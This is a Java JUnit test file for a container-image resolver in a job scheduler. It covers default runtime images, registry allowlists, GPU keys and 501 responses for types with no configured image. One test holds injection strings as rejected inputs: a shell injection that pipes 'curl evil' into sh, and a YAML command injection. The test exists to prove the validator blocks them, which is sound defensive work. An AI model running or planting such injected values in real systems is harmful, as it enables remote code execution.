package graal.systems.system.scheduler.k8s;

/*-
 * #%L
 * Graal Platform
 * %%
 * Copyright (C) 2024 GraalSystems
 * SPDX-License-Identifier: Apache-2.0
 * #L%
 */

import graal.systems.system.BashOptions;
import graal.systems.system.Job;
import graal.systems.system.PythonOptions;
import graal.systems.system.SparkOptions;
import graal.systems.system.TensorflowOptions;
import graal.systems.core.FeatureDisabledException;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * The type → image table, and its three rules: the Harbor default, the explicit {@code docker_image}
 * that wins, and the 501 for a type without an image — never a Docker Hub pull.
 */
class RuntimeImageResolverTest {

    @Test
    @DisplayName("without docker_image, a python job takes the configured runtime image")
    void aPythonJobTakesTheConfiguredImage() {
        assertThat(TestRuntimeImages.resolver().resolve(job(new PythonOptions())))
                .isEqualTo("registry.example.com/graal-runtime/python:3.11");
        assertThat(TestRuntimeImages.resolver().resolve(job(new SparkOptions())))
                .isEqualTo("registry.example.com/graal-runtime/spark-py:3.5.9");
        assertThat(TestRuntimeImages.resolver().resolve(job(new BashOptions())))
                .isEqualTo("registry.example.com/graal-runtime/toolbox:3.21");
    }

    @Test
    @DisplayName("the configuration wins over the default (k3d override, another registry)")
    void theConfigurationWins() {
        RuntimeImageResolver resolver = TestRuntimeImages.of(Map.of(
                RuntimeImageResolver.PYTHON, "graal-runtime-python:local",
                RuntimeImageResolver.TOOLBOX, "graal-runtime-toolbox:local"));

        assertThat(resolver.resolve(job(new PythonOptions()))).isEqualTo("graal-runtime-python:local");
        assertThat(resolver.toolbox()).isEqualTo("graal-runtime-toolbox:local");
    }

    @Test
    @DisplayName("an explicit docker_image in the job wins — it is a field of the contract")
    void anExplicitDockerImageWins() {
        PythonOptions options = new PythonOptions();
        options.setDockerImage("registry.example.com/graal/mon-image:1.0");

        assertThat(TestRuntimeImages.resolver().resolve(job(options)))
                .isEqualTo("registry.example.com/graal/mon-image:1.0");
    }

    @Test
    @DisplayName("R0.5: a docker_image outside the allowed registries (docker.io/evil) is refused with 400")
    void anExplicitDockerImageFromAnotherRegistryIsRefused() {
        PythonOptions options = new PythonOptions();
        options.setDockerImage("docker.io/evil");

        assertThatThrownBy(() -> TestRuntimeImages.resolver().resolve(job(options)))
                .isInstanceOfSatisfying(graal.systems.core.InternalException.class,
                        e -> assertThat(e.getError().getCode()).isEqualTo("IMAGE_REGISTRY_NOT_ALLOWED"));

        // Review of 2026-09-29: an allowed prefix followed by a shell injection (flink/spark .run.sh)
        // or a YAML one (pod.yaml, dask) no longer passes.
        for (String injected : new String[]{"registry.example.com/x;curl evil|sh",
                "registry.example.com/x\n  command: [sh]"}) {
            options.setDockerImage(injected);
            assertThatThrownBy(() -> TestRuntimeImages.resolver().resolve(job(options)))
                    .isInstanceOfSatisfying(graal.systems.core.InternalException.class,
                            e -> assertThat(e.getError().getCode()).isEqualTo("INVALID_IMAGE"));
        }

        // A false friend of a prefix does not pass either.
        options.setDockerImage("registry.example.com.evil.example/x:1");
        assertThatThrownBy(() -> TestRuntimeImages.resolver().resolve(job(options)))
                .isInstanceOf(graal.systems.core.InternalException.class);
    }

    @Test
    @DisplayName("R0.5: the allowlist is configurable (graal.runtime.allowed-registries)")
    void theAllowlistIsConfigurable() {
        PythonOptions options = new PythonOptions();
        options.setDockerImage("registry.example/team/img:1");
        org.springframework.core.env.StandardEnvironment environment = new org.springframework.core.env.StandardEnvironment();
        environment.getPropertySources().addFirst(new org.springframework.core.env.MapPropertySource("allow",
                Map.of("graal.runtime.allowed-registries", "registry.example.com/, registry.example")));

        assertThat(new RuntimeImageResolver(environment).resolve(job(options))).isEqualTo("registry.example/team/img:1");
    }

    @Test
    @DisplayName("DP-1: without configuration, NO image (501 per type) and NO registry accepted for a docker_image")
    void withoutConfigurationThereIsNoImageAndNoRegistry() {
        RuntimeImageResolver empty = RuntimeImageResolver.empty();
        for (String name : new String[]{RuntimeImageResolver.PYTHON, RuntimeImageResolver.SPARK, RuntimeImageResolver.BASH,
                RuntimeImageResolver.TOOLBOX}) {
            assertThatThrownBy(() -> empty.require(name)).as(name).isInstanceOf(FeatureDisabledException.class);
        }
        assertThat(empty.allowedRegistries()).isEmpty();
        PythonOptions options = new PythonOptions();
        options.setDockerImage("registry.example.com/graal-runtime/python:3.11");
        assertThatThrownBy(() -> empty.resolve(job(options)))
                .isInstanceOfSatisfying(graal.systems.core.InternalException.class,
                        e -> assertThat(e.getError().getCode()).isEqualTo("IMAGE_REGISTRY_NOT_ALLOWED"));
    }

    @Test
    @DisplayName("a type with no configured image answers 501 feature_disabled, not Docker Hub")
    void anUnknownTypeIsAFeatureDisabled() {
        assertThatThrownBy(() -> TestRuntimeImages.resolver().resolve(job(new TensorflowOptions())))
                .isInstanceOf(FeatureDisabledException.class)
                .hasMessageContaining("runtime-image/tensorflow");
        assertThatThrownBy(() -> TestRuntimeImages.of(Map.of()).toolbox())
                .isInstanceOf(FeatureDisabledException.class)
                .hasMessageContaining("runtime-image/toolbox");
    }

    @Test
    @DisplayName("beam (§3.22): Java driver on beam-java, Python on beam-python; TaskManagers flink-beam, missing: 501")
    void beamPythonTakesBeamPythonAndFlinkBeam() {
        RuntimeImageResolver resolver = TestRuntimeImages.of(Map.of(
                "beam-java", "registry.example.com/graal-runtime/beam-java:abc",
                "beam-python", "registry.example.com/graal-runtime/beam-python:abc",
                "flink-beam", "registry.example.com/graal-runtime/flink-beam:abc"));
        graal.systems.system.BeamOptions beam = new graal.systems.system.BeamOptions();
        assertThat(resolver.resolve(job(beam))).isEqualTo("registry.example.com/graal-runtime/beam-java:abc");
        beam.setLanguage("Python");
        assertThat(RuntimeImageResolver.typeOf(beam)).isEqualTo(RuntimeImageResolver.BEAM_PYTHON);
        assertThat(resolver.resolve(job(beam))).isEqualTo("registry.example.com/graal-runtime/beam-python:abc");
        assertThat(resolver.require(RuntimeImageResolver.FLINK_BEAM)).isEqualTo("registry.example.com/graal-runtime/flink-beam:abc");

        RuntimeImageResolver withoutFlinkBeam = TestRuntimeImages.of(Map.of(
                "beam-python", "registry.example.com/graal-runtime/beam-python:abc", "flink-beam", " "));
        assertThatThrownBy(() -> withoutFlinkBeam.require(RuntimeImageResolver.FLINK_BEAM))
                .isInstanceOf(FeatureDisabledException.class)
                .hasMessageContaining("runtime-image/flink-beam");
    }

    @Test
    @DisplayName("F4.3: a gpu job takes the key <type>-gpu, never a suffix stuck to the CPU image; missing: 501")
    void aGpuJobUsesItsGpuKey() {
        graal.systems.system.PytorchOptions options = new graal.systems.system.PytorchOptions();
        options.setGpu(true);
        RuntimeImageResolver resolver = TestRuntimeImages.of(Map.of(
                "pytorch", "registry.example.com/graal-runtime/python-ml:abc",
                "pytorch-gpu", "registry.example.com/graal-runtime/pytorch-gpu:abc"));

        assertThat(resolver.resolve(job(options))).isEqualTo("registry.example.com/graal-runtime/pytorch-gpu:abc");
        assertThatThrownBy(() -> TestRuntimeImages.of(Map.of("pytorch", "registry.example.com/graal-runtime/python-ml:abc"))
                .resolve(job(options)))
                .isInstanceOf(FeatureDisabledException.class)
                .hasMessageContaining("runtime-image/pytorch-gpu");
        PythonOptions python = new PythonOptions();
        python.setGpu(true);
        python.setDockerImage("registry.example.com/graal/mon-image:1");
        assertThat(resolver.resolve(job(python))).as("explicit image: as is").isEqualTo("registry.example.com/graal/mon-image:1");
    }

    private static Job job(graal.systems.system.Options options) {
        Job job = new Job();
        job.setId("job-id");
        job.setOptions(options);
        return job;
    }
}
